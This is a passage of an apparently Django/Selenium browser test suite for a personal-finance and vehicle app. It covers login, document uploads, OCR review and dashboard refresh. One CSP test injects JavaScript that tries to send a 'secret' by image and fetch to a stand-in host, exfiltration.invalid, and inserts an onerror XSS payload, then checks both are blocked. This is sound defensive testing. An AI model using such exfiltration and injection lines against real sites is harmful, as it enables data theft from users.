                        continue
                    csp_refused.append((path, message[:200]))
            # The enforced policy must stop image and fetch exfiltration. Top-level navigation is not covered.
            self.selenium.get(f"{self.live_server_url}/expenses/")
            self.selenium.get_log("browser")
            self.selenium.execute_async_script(
                "const done = arguments[arguments.length-1];"
                "new Image().src = 'https://exfiltration.invalid/pixel.png?secret=1';"
                "fetch('https://exfiltration.invalid/collect', {method: 'POST', body: 'secret'})"
                ".catch(() => {}).finally(() => setTimeout(done, 300));")
            blocked = [entry["message"] for entry in self.selenium.get_log("browser")
                       if "exfiltration.invalid" in entry.get("message", "")
                       and "Content Security Policy" in entry["message"]]
            # An injected handler does not run at all (S9).
            self.selenium.execute_script("document.body.insertAdjacentHTML('beforeend', '<img src=x onerror=\"window.__injected=1\">')")
            self.selenium.execute_async_script("setTimeout(arguments[0], 500)")
            self.assertIsNone(self.selenium.execute_script("return window.__injected || null"))
        report_dir = os.environ.get("ALFRED_SEC01_REPORT_DIR")
        if report_dir:
            Path(report_dir).mkdir(parents=True, exist_ok=True)
            (Path(report_dir) / "csp-page-sweep.json").write_text(json.dumps({
                "pages": pages, "unsafe": unsafe, "csp_refused": csp_refused}, indent=2), encoding="utf-8")
        self.assertEqual(unsafe, [])
        self.assertEqual(csp_refused, [])
        self.assertTrue(any("img-src" in message for message in blocked), blocked)
        self.assertTrue(any("connect-src" in message for message in blocked), blocked)

    def _create_unknown_statement_upload(self):
        return StatementUpload.objects.create(
            user=self.user,
            source="bank_statement",
            file_name="unknown-layout-bank-statement.pdf",
            parser_status="needs_review",
            parse_confidence=0.22,
            imported_count=1,
            extracted_payload={
                "extraction_method": "rapidocr_unknown_statement_layout",
                "raw_text_excerpt": (
                    "HDFC Bank Statement Selenium User AC 50100000000001 "
                    "Period 01-03-2026 to 31-03-2026"
                ),
                "extraction_review": {
                    "field_candidates": [
                        {
                            "field_type": "institution",
                            "field_name": "bank",
                            "label": "Institution",
                            "value": "HDFC Bank",
                            "confidence": 0.83,
                            "source": "unknown_statement_ocr",
                            "context": "HDFC Bank Statement",
                            "page": 1,
                        },
                        {
                            "field_type": "holder",
                            "field_name": "holder",
                            "label": "Holder",
                            "value": "Selenium User",
                            "confidence": 0.79,
                            "source": "unknown_statement_ocr",
                            "context": "Statement Selenium User",
                            "page": 1,
                        },
                        {
                            "field_type": "account no",
                            "field_name": "acct-no",
                            "label": "AC",
                            "value": "50100000000001",
                            "confidence": 0.76,
                            "source": "unknown_statement_ocr",
                            "context": "AC 50100000000001",
                            "page": 1,
                        },
                        {
                            "field_type": "from date",
                            "field_name": "period start",
                            "label": "Period Start",
                            "value": "2026-03-01",
                            "confidence": 0.74,
                            "source": "unknown_statement_ocr",
                            "context": "Period 01-03-2026",
                            "page": 1,
                        },
                        {
                            "field_type": "to date",
                            "field_name": "period end",
                            "label": "Period End",
                            "value": "2026-03-31",
                            "confidence": 0.74,
                            "source": "unknown_statement_ocr",
                            "context": "to 31-03-2026",
                            "page": 1,
                        },
                    ],
                    "ocr_pages": [
                        {
                            "page": 1,
                            "width": 1000,
                            "height": 1400,
                            "preview": "HDFC Bank Statement Selenium User AC 50100000000001",
                            "variant": "unknown_statement_layout",
                            "regions": [
                                {
                                    "text": "HDFC Bank Statement Selenium User",
                                    "confidence": 0.42,
                                    "bbox": [[30, 95], [780, 95], [780, 135], [30, 135]],
                                    "origin": "mobile_photo",
                                },
                                {
                                    "text": "AC 50100000000001 Period 01-03-2026 to 31-03-2026",
                                    "confidence": 0.39,
                                    "bbox": [[32, 180], [880, 180], [880, 226], [32, 226]],
                                    "origin": "mobile_photo",
                                },
                            ],
                        }
                    ],
                    "recovery_steps": [{"step": "cross_family_unknown_layout", "status": "mapped"}],
                    "attempts": [{"method": "rapidocr_unknown_statement_layout", "quality": 0.66}],
                },
            },
        )

    def _login_browser(self):
        self.selenium.get(f"{self.live_server_url}/login/")
        self.selenium.delete_all_cookies()
        self.selenium.get(f"{self.live_server_url}/login/?next=/login/")
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, "id_username"))).send_keys(self.user.username)
        self.selenium.find_element(self.By.ID, "id_password").send_keys("Pass12345!")
        self.selenium.find_element(self.By.CSS_SELECTOR, "button[type='submit']").click()
        self.wait.until(lambda driver: driver.execute_script("return document.body.dataset.authenticated") == "true")
        self._install_authenticated_session_cookie()

    def _install_authenticated_session_cookie(self):
        client = Client()
        client.force_login(self.user)
        self.selenium.get(f"{self.live_server_url}/dashboard/")
        self.selenium.add_cookie(
            {
                "name": settings.SESSION_COOKIE_NAME,
                "value": client.cookies[settings.SESSION_COOKIE_NAME].value,
                "path": "/",
            }
        )
        self.selenium.get(f"{self.live_server_url}/dashboard/")
        self.wait.until(lambda driver: driver.execute_script("return document.body.dataset.authenticated") == "true")

    def _prove_dashboard_live_refresh(self):
        self.selenium.get(f"{self.live_server_url}/dashboard/")
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, "dashboardRoot")))
        self.wait.until(lambda driver: driver.execute_script("return Boolean(window.Alfred && window.loadDashboard);"))

        result = self.selenium.execute_async_script(
            """
            const done = arguments[arguments.length - 1];
            window.Chart = window.Chart || function() {
                this.destroy = function() {};
            };
            const originalFetchJSON = window.Alfred.fetchJSON;
            const urls = [];
            window.Alfred.fetchJSON = function(url, options = {}) {
                urls.push(String(url));
                return originalFetchJSON(url, options);
            };
            Promise.resolve(window.loadDashboard({ live: true }))
                .then(() => done({
                    ok: true,
                    urls,
                    healthScore: document.getElementById("healthScoreValue")?.textContent || "",
                }))
                .catch(error => done({ ok: false, error: error.message || String(error), urls }));
            """
        )
        self.assertTrue(result["ok"], result)
        self.assertIn("/api/expenses/dashboard/", result["urls"])
        self.wait.until(lambda driver: driver.find_element(self.By.ID, "dashboardRoot").is_displayed())

    def _upload_statement_from_document_center(self):
        self._open_document_center()

        upload_path = ""
        try:
            with tempfile.NamedTemporaryFile(delete=False, suffix=".pdf") as statement:
                statement.write(b"%PDF-1.7 truncated browser statement")
                upload_path = statement.name

            self.Select(self.selenium.find_element(self.By.ID, "documentStatementKind")).select_by_value("bank_statement")
            self.selenium.find_element(self.By.ID, "documentStatementFile").send_keys(upload_path)
            submit = self.selenium.find_element(self.By.CSS_SELECTOR, "#documentStatementForm button[type='submit']")
            self.selenium.execute_script("arguments[0].scrollIntoView({block: 'center', behavior: 'instant'});", submit)
            try:
                submit.click()
            except self.WebDriverException:
                self.selenium.execute_script("arguments[0].click();", submit)

            file_name = Path(upload_path).name
            self.wait.until(lambda driver: StatementUpload.objects.filter(user=self.user, file_name=file_name).exists())
            upload = StatementUpload.objects.get(user=self.user, file_name=file_name)
            self.assertIn(upload.parser_status, {"parsed", "needs_review", "failed"})
        finally:
            if upload_path:
                try:
                    Path(upload_path).unlink(missing_ok=True)
                except PermissionError:
                    pass

    def _submit_vehicle_setup_form(self):
        self.selenium.get(f"{self.live_server_url}/bike-service/")
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, "bikeProfileForm")))
        self.wait.until(lambda driver: driver.execute_script("return Boolean(window.Alfred && window.submitBikeProfile);"))
        self.selenium.execute_script("window.Alfred.disableLiveRefresh && window.Alfred.disableLiveRefresh('bike-service-live');")

        display_name = "Selenium Honda Dio"
        self.Select(self.selenium.find_element(self.By.ID, "bikeProfileVehicleType")).select_by_value("scooter")
        self._replace_field("bikeCatalogMakeSelect", "Honda")
        self._replace_field("bikeProfileDisplayName", display_name)
        self._replace_field("bikeProfileModelName", "Dio")
        self._replace_field("bikeProfileVehicleNumber", "KA05BR1234")
        self.Select(self.selenium.find_element(self.By.ID, "bikeProfileClass")).select_by_value("scooter")
        self._replace_field("bikeProfileMileage", "48")

        submit = self.selenium.find_element(self.By.ID, "bikeProfileSubmit")
        self.selenium.execute_script("arguments[0].scrollIntoView({block: 'center', behavior: 'instant'});", submit)
        try:
            submit.click()
        except self.WebDriverException:
            self.selenium.execute_script("arguments[0].click();", submit)

        self.wait.until(lambda driver: BikeProfile.objects.filter(user=self.user, display_name=display_name).exists())
        profile = BikeProfile.objects.get(user=self.user, display_name=display_name)
        self.assertEqual(profile.make, "Honda")
        self.assertEqual(profile.model_name, "Dio")
        self.assertEqual(profile.vehicle_type, "scooter")
        # The message reports what the catalog check found, never "verified" for a custom vehicle (in-app check 2026-12-12).
        self.wait.until(lambda driver: "Vehicle profile saved" in driver.find_element(self.By.ID, "bikeProfileFeedback").text)
        feedback = self.selenium.find_element(self.By.ID, "bikeProfileFeedback").text
        if profile.verification_status == "custom":
            self.assertIn("no catalog match, so it stays unverified", feedback)
        else:
            self.assertIn(profile.get_verification_status_display(), feedback)
        self.assertNotIn("verified against", feedback)

    def _replace_field(self, element_id, value):
        element = self.wait.until(self.EC.presence_of_element_located((self.By.ID, element_id)))
        element.clear()
        element.send_keys(value)

    def _capture_browser_artifacts(self, driver=None, failed=False):
        driver = driver or getattr(self, "selenium", None)
        if not driver:
            return

        artifact_dir = Path(os.environ.get("ALFRED_BROWSER_ARTIFACT_DIR", "artifacts/browser"))
        if not artifact_dir.is_absolute():
            artifact_dir = Path.cwd() / artifact_dir
        artifact_dir.mkdir(parents=True, exist_ok=True)

        timestamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
        safe_name = "".join(char if char.isalnum() or char in {"-", "_"} else "_" for char in self.id())[-150:]
        stem = f"{timestamp}-{safe_name}"
        notes = []

        try:
            driver.save_screenshot(str(artifact_dir / f"{stem}.png"))
        except Exception as exc:
            notes.append(f"screenshot failed: {exc}")

        try:
            (artifact_dir / f"{stem}.html").write_text(driver.page_source or "", encoding="utf-8")
        except Exception as exc:
            notes.append(f"page source failed: {exc}")

        browser_logs = []
        try:
            browser_logs = driver.get_log("browser")
            (artifact_dir / f"{stem}.browser.log").write_text(
                "\n".join(json.dumps(item, sort_keys=True) for item in browser_logs),
                encoding="utf-8",
            )
        except Exception as exc:
            notes.append(f"browser log unavailable: {exc}")

        metadata = {
            "test": self.id(),
            "captured_at_utc": datetime.now(timezone.utc).isoformat(),
            "current_url": "",
            "title": "",
            "notes": notes,
        }
        try:
            metadata["current_url"] = driver.current_url
            metadata["title"] = driver.title
        except Exception as exc:
            metadata["notes"].append(f"metadata failed: {exc}")
        # CI artifacts are hard to retrieve, so a failure also logs a short synthetic-data summary.
        try:
            calls = driver.execute_script(
                "return performance.getEntriesByType('resource').filter(e=>e.name.includes('/api/'))"
                ".map(e=>Math.round(e.startTime)+'+'+Math.round(e.duration)+'ms '+new URL(e.name).pathname)")
            text = driver.execute_script("return (document.querySelector('main')||document.body).innerText.slice(0,1500)")
        except Exception as exc:
            calls, text = [], f"page summary failed: {exc}"
        summary = (f"\nBROWSER FAILURE {self.id()} url={metadata['current_url']} "
              f"open_server_requests={getattr(self, 'active_requests', 'n/a')}\n"
              f"console: {[item.get('message') for item in browser_logs if item.get('level') == 'SEVERE']}\n"
              f"completed api calls: {calls}\npage text: {text}\n")
        if failed:  # ASCII only: the CI runner echoes output through a cp1252 console.
            print(summary.encode("ascii", "backslashreplace").decode(), file=sys.stderr, flush=True)

        try:
            (artifact_dir / f"{stem}.json").write_text(json.dumps(metadata, indent=2, sort_keys=True), encoding="utf-8")
        except Exception:
            return

    def _disable_live_refresh_timers(self):
        driver = getattr(self, "selenium", None)
        if not driver:
            return
        try:
            driver.execute_script(
                """
                if (window.Alfred && window.Alfred.disableLiveRefresh) {
                    [
                        "dashboard-live",
                        "documents-live",
                        "bike-service-live",
                        "project-details-live",
                        "expenses-live",
                    ].forEach(key => window.Alfred.disableLiveRefresh(key));
                }
                """
            )
        except Exception:
            return

    def _park_browser_between_tests(self):
        driver = getattr(self, "selenium", None)
        if not driver:
            return
        try:
            driver.get("about:blank")
            driver.delete_all_cookies()
        except Exception:
            return

    def _open_document_center(self):
        # Exercise the actual template, DOMContentLoaded handlers and form wiring.
        self.selenium.get(f"{self.live_server_url}/documents/")
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, "documentCenterRoot")))
        self.wait.until(lambda driver: driver.execute_script("return Boolean(window.Alfred && window.submitDocumentCorrection);"))
        # The initial async render changes panel positions; wait before a real pointer click.
        self.wait.until(lambda driver: driver.find_elements(self.By.CSS_SELECTOR, '#documentCenterCards article'))
        self.selenium.execute_script("""
            window.__lastCorrectionError = "";
            const originalFetchJSON = window.Alfred.fetchJSON;
            window.Alfred.fetchJSON = function(url, options = {}) {
                const isCorrection = url === "/api/documents/review-queue/resolve/";
                if (isCorrection) window.__lastCorrectionRequest = options.body || "";
                return originalFetchJSON(url, options).then(data => {
                    if (isCorrection) window.__lastCorrectionResult = data;
                    return data;
                }).catch(error => {
                    if (isCorrection) window.__lastCorrectionError = error.message || String(error);
                    throw error;
                });
            };
        """)

    def _assert_review_survives_live_refresh(self, scope):
        result = self.selenium.execute_async_script("""
            const scope = arguments[0];
            const done = arguments[arguments.length - 1];
            const root = document.getElementById("documentCenterRoot");
            const form = document.querySelector(`#documentReviewQueue form[id^="review-form-${scope}"]`);
            const values = JSON.stringify(Object.fromEntries(new FormData(form)));
            window.loadDocumentCenter({ live: true }).then(() => done({
                contained: root.contains(form),
                unchanged: form.isConnected && values === JSON.stringify(Object.fromEntries(new FormData(form))),
                open: form.closest("details").open,
            })).catch(error => done({ error: error.message }));
        """, scope)
        self.assertEqual(result, {"contained": True, "unchanged": True, "open": True})

    def _open_review_summary(self, label):
        last_error = None
        for _attempt in range(5):
            try:
                summary = self.wait.until(
                    self.EC.presence_of_element_located(
                        (self.By.XPATH, f"//*[@id='documentReviewQueue']//summary[normalize-space()='{label}']")
                    )
                )
                self.selenium.execute_script(
                    "arguments[0].scrollIntoView({block: 'center', behavior: 'instant'}); arguments[0].closest('details').open = true;",
                    summary,
                )
                return
            except (self.StaleElementReferenceException, self.WebDriverException) as exc:
                last_error = exc
        if last_error:
            raise last_error

    def _click_candidate(self, field_name, value):
        last_error = None
        for _attempt in range(5):
            try:
                self.wait.until(
                    lambda driver: len(
                        driver.find_elements(self.By.CSS_SELECTOR, "#documentReviewQueue button[data-field-name]")
                    )
                    > 0
                )
                button = self.selenium.find_element(
                    self.By.CSS_SELECTOR,
                    f'#documentReviewQueue button[data-field-name="{field_name}"][data-field-value="{value}"]',
                )
                self.selenium.execute_script("arguments[0].scrollIntoView({block: 'center', behavior: 'instant'});", button)
                try:
                    button.click()
                except self.WebDriverException:
                    self.selenium.execute_script("arguments[0].click();", button)
                return
            except (self.StaleElementReferenceException, self.WebDriverException) as exc:
                last_error = exc
        available = self.selenium.execute_script(
            """
            return Array.from(document.querySelectorAll("#documentReviewQueue button[data-field-name]")).map(button => ({
                field: button.dataset.fieldName,
                value: button.dataset.fieldValue,
                text: button.textContent.trim(),
                visible: Boolean(button.offsetWidth || button.offsetHeight || button.getClientRects().length),
            }));
            """
        )
        if last_error:
            raise AssertionError(
                f"Could not click candidate {field_name}={value}. Available buttons: {available}"
            ) from last_error

    def _review_field(self, field_name, *, scope="vehicle_document"):
        return self.wait.until(
            self.EC.presence_of_element_located(
                (
                    self.By.CSS_SELECTOR,
                    f'#documentReviewQueue form[id^="review-form-{scope}"] [name="{field_name}"]',
                )
            )
        )
